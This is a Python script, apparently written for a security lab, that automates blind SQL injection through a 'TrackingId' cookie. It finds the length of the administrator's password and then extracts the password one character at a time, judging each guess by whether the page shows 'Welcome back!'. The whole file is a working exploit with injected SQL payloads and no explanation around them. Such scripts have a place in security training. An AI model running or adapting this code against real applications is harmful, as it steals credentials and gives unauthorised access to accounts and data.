import os
import requests
import time
import string
from dotenv import load_dotenv

load_dotenv()

charset = string.ascii_lowercase + string.digits + string.punctuation

# Loaded from .env — no credentials hardcoded in source
url = os.getenv("BURT_URL")
session_cookie = os.getenv("BURT_SESSION")
base_tracking_id = os.getenv("BURT_TRACKING_ID")

if not all([url, session_cookie, base_tracking_id]):
    raise SystemExit(
        "Missing config. Set BURT_URL, BURT_SESSION and BURT_TRACKING_ID in your .env file."
    )


def send_payload(payload):
    cookie = {
        "TrackingId": base_tracking_id + payload,
        "session": session_cookie
    }
    try:
        r = requests.get(url, cookies=cookie, timeout=10)
        return r
    except requests.exceptions.RequestException as e:
        print(f"Request failed: {e}")
        return None

def get_length():
    for i in range(1, 101):
        payload = f"' AND LENGTH((SELECT password FROM users WHERE username='administrator'))={i}--"
        r = send_payload(payload)
        if r is None:
            return None
        print(f"Tried length={i}, status={r.status_code}, response length={len(r.text)}")
        if "Welcome back!" in r.text:
            return i
        time.sleep(0.1)
    return None

def get_password(length):
    found_password = ""
    for pos in range(1, length + 1):
        found_char = None
        for c in charset:
            payload = (
                f"' AND SUBSTRING((SELECT password FROM users WHERE username='administrator'),"
                f"{pos},1)='{c}'--"
            )
            r = send_payload(payload)
            if r is None:
                return found_password  # stop early if request fails
            if "Welcome back!" in r.text:
                found_char = c
                print(f"Position {pos}: found '{c}'")
                break
            time.sleep(0.05)
        if found_char:
            found_password += found_char
        else:
            print(f"No match found at position {pos} — stopping.")
            break
    return found_password

if __name__ == "__main__":
    length = get_length()
    if length is None:
        print("Could not determine password length — check the true/false signal or URL.")
    else:
        print(f"Password length is: {length}")
        password = get_password(length)
        print(f"Recovered password: {password}")


    